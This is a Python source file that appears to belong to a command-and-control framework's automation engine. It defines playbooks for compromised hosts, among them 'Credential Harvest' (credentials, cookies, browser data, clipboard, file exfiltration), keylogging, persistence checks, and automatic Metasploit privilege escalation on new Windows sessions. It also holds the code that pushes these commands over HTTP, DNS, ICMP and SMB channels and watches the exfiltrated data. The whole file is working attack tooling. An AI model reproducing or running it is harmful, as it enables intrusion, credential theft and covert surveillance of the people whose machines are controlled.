import asyncio
import json
import time

from . import database as db


EXAMPLE_PLAYBOOKS = [
    {
        "name": "Initial Recon",
        "description": "Run basic recon on new sessions. Enable and set trigger to on_session_new.",
        "trigger_type": "manual",
        "steps": [
            {"type": "cmd", "command": "recon", "arg": "", "wait_seconds": 5},
            {"type": "cmd", "command": "screenshot", "arg": "", "wait_seconds": 2},
            {"type": "cmd", "command": "keylogger", "arg": "", "wait_seconds": 0},
        ],
    },
    {
        "name": "Credential Harvest",
        "description": "Grab credentials, cookies, and browser data. Run manually on high-value targets.",
        "trigger_type": "manual",
        "steps": [
            {"type": "cmd", "command": "credentials", "arg": "", "wait_seconds": 10},
            {"type": "cmd", "command": "file_exfil", "arg": "", "wait_seconds": 5},
            {"type": "cmd", "command": "clipboard", "arg": "", "wait_seconds": 0},
        ],
    },
    {
        "name": "Persistence Check",
        "description": "Verify persistence and evasion are active. Set trigger to on_schedule with a cron.",
        "trigger_type": "manual",
        "steps": [
            {"type": "cmd", "command": "recon", "arg": "", "wait_seconds": 3},
            {"type": "cmd", "command": "screenshot", "arg": "", "wait_seconds": 0},
        ],
    },
    {
        "name": "Auto MSF Escalate (Windows)",
        "description": "On new Windows session: recon → wait for output → if already admin skip privesc → open MSF tunnel → run local exploit suggester → persist.",
        "trigger_type": "on_session_new",
        "trigger_config": json.dumps({"os_filter": "windows"}),
        "steps": [
            {"type": "cmd",        "command": "recon",      "arg": "",  "wait_seconds": 2},
            {"type": "wait_exfil", "tag_name": "RECON",     "timeout_seconds": 30},
            {"type": "condition",  "check": "has_priv",     "value": "admin",
             "then_step": 5,       "else_step": 3},
            {"type": "msf_tunnel", "timeout": 60},
            {"type": "msf_module", "module_type": "post",
             "module": "post/multi/recon/local_exploit_suggester",
             "wait": True,         "wait_seconds": 20},
            {"type": "cmd",        "command": "persist",    "arg": "",  "wait_seconds": 0},
        ],
    },
]


async def _eval_condition(check: str, value: str, session, session_id: str, cfg: dict) -> bool:
    if check == "os_contains":
        os_type = getattr(session, "os_type", "") or ""
        return value.lower() in os_type.lower()

    if check == "exfil_contains":
        from .state import get_exfil_dir
        from .listeners import TAG_SUBDIRS
        tag = cfg.get("tag", "RECON")
        tag_dir = get_exfil_dir() / session_id / TAG_SUBDIRS.get(tag.upper(), tag.lower())
        if tag_dir.exists():
            for f in sorted(tag_dir.iterdir(), reverse=True)[:3]:
                try:
                    if value.lower() in f.read_text(errors="ignore").lower():
                        return True
                except Exception:
                    pass
        return False

    if check == "has_msf_tunnel":
        from .msf_manager import active_tunnels
        t = active_tunnels.get(session_id)
        return t is not None and t.status == "running"

    if check == "has_priv":
        from .state import get_exfil_dir
        from .listeners import TAG_SUBDIRS
        recon_dir = get_exfil_dir() / session_id / TAG_SUBDIRS.get("RECON", "recon")
        if recon_dir.exists():
            for f in sorted(recon_dir.iterdir(), reverse=True)[:1]:
                try:
                    content = f.read_text(errors="ignore").lower()
                    if value == "root" and ("root" in content or "uid=0" in content):
                        return True
                    if value == "admin" and ("administrator" in content or "elevated" in content):
                        return True
                except Exception:
                    pass
        return False

    return False


async def execute_playbook(playbook_id: str, session_id: str):
    from .state import (shell_sessions, http_sessions_rev, http_pending_cmds)

    pb = await db.get_playbook(playbook_id)
    if not pb or not pb.get("enabled"):
        return

    session = shell_sessions.get(session_id)
    if not session:
        return

    created_by = pb.get("created_by", "")

    try:
        steps = json.loads(pb["steps_json"])
    except Exception:
        return

    via = getattr(session, "via", "shell")

    i = 0
    while i < len(steps):
        step = steps[i]
        i += 1
        step_type = step.get("type", "cmd")

        if step_type == "cmd":
            cmd = step.get("command", "")
            arg = step.get("arg", "")
            if not cmd:
                continue
            cmd_str = f"{cmd}:{arg}" if arg else cmd
            try:
                if via in ("http", "https", "ws", "wss", "icmp", "dns", "smb", "deaddrop", "saas") or session_id in http_sessions_rev:
                    raw_sid = http_sessions_rev.get(session_id)
                    if raw_sid:
                        prev = http_pending_cmds.get(raw_sid, "")
                        http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
                elif via == "exfil":
                    session.writer.write(f"<<<CMD:{cmd_str}>>>\n".encode())
                    await session.writer.drain()
                else:
                    session.writer.write(f"\x01C2:{cmd_str}\n".encode())
                    await session.writer.drain()
            except Exception:
                break

            wait = step.get("wait_seconds", 0)
            if wait and wait > 0:
                await asyncio.sleep(min(wait, 300))

        elif step_type in ("wait", "sleep"):
            wait = step.get("seconds", step.get("duration_seconds", 5))
            await asyncio.sleep(min(wait, 300))

        elif step_type == "wait_exfil":
            from .state import get_exfil_dir, _tag_from_filename
            tag = step.get("tag_name", "")
            timeout = min(int(step.get("timeout_seconds", 60)), 600)
            if not tag:
                continue
            tag_upper = tag.upper()
            exfil_session_dir = get_exfil_dir() / session_id
            deadline = time.time() + timeout
            seen_before = set()
            if exfil_session_dir.exists():
                seen_before = {p.name for p in exfil_session_dir.rglob("*") if p.is_file() and p.suffix != ".meta"}
            while time.time() < deadline:
                await asyncio.sleep(2)
                if not exfil_session_dir.exists():
                    continue
                for p in exfil_session_dir.rglob("*"):
                    if not p.is_file() or p.suffix == ".meta":
                        continue
                    if p.name not in seen_before and _tag_from_filename(p.name).upper() == tag_upper:
                        break
                else:
                    continue
                break

        elif step_type == "msf_tunnel":
            from .msf_manager import active_tunnels
            if session_id not in active_tunnels:
                try:
                    from .routes.exploit import _start_msf_tunnel_for_session
                    await _start_msf_tunnel_for_session(session_id, created_by)
                except Exception:
                    pass
            timeout = min(int(step.get("timeout", 60)), 300)
            deadline = asyncio.get_event_loop().time() + timeout
            while asyncio.get_event_loop().time() < deadline:
                t = active_tunnels.get(session_id)
                if t and t.status == "running":
                    break
                await asyncio.sleep(2)

        elif step_type == "msf_module":
            from .msf_manager import active_tunnels, rpc_for
            module_path = step.get("module", "")
            module_type = step.get("module_type", "post")
            options = dict(step.get("options", {}))
            if not module_path:
                continue
            tunnel = active_tunnels.get(session_id)
            if tunnel and tunnel.msf_session_id:
                options.setdefault("SESSION", tunnel.msf_session_id)
            try:
                await rpc_for(created_by, "module.execute", module_type, module_path, options)
            except Exception:
                pass
            wait = step.get("wait_seconds", 0)
            if wait and wait > 0:
                await asyncio.sleep(min(wait, 300))

        elif step_type == "condition":
            check = step.get("check", "")
            value = str(step.get("value", ""))
            then_step = step.get("then_step")
            else_step = step.get("else_step")
            result = await _eval_condition(check, value, session, session_id, step)
            jump = then_step if result else else_step
            if jump is not None:
                i = int(jump)


async def check_playbook_triggers(trigger_type: str, context: dict):
    playbooks = await db.get_playbooks_by_trigger(trigger_type)
    for pb in playbooks:
        session_id = context.get("session_id")
        if not session_id:
            from .state import shell_sessions
            for sid in shell_sessions:
                asyncio.create_task(execute_playbook(pb["id"], sid))
            continue

        trigger_config = pb.get("trigger_config", "")
        if trigger_config:
            try:
                cfg = json.loads(trigger_config)
                os_filter = cfg.get("os_filter", "")
                if os_filter:
                    session_os = context.get("os", "")
                    if os_filter.lower() not in (session_os or "").lower():
                        continue
                gate_filter = cfg.get("gate_filter", "")
                if gate_filter and context.get("gate_id") != gate_filter:
                    continue
                via_filter = cfg.get("via_filter", "")
                if via_filter and context.get("via", "") != via_filter:
                    continue
            except Exception:
                pass

        asyncio.create_task(execute_playbook(pb["id"], session_id))
